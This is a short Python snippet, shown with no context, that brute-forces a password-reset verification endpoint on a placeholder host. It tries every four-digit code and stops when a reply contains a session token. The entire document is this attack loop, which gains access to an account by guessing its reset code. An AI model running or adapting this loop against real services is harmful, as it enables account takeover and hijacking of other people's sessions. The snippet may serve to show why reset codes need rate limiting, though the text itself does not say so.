for n in range(10000):
    reply = client.post("https://service.example/reset/verify", json={"code": n})
    if "sessionToken" in reply:
        break
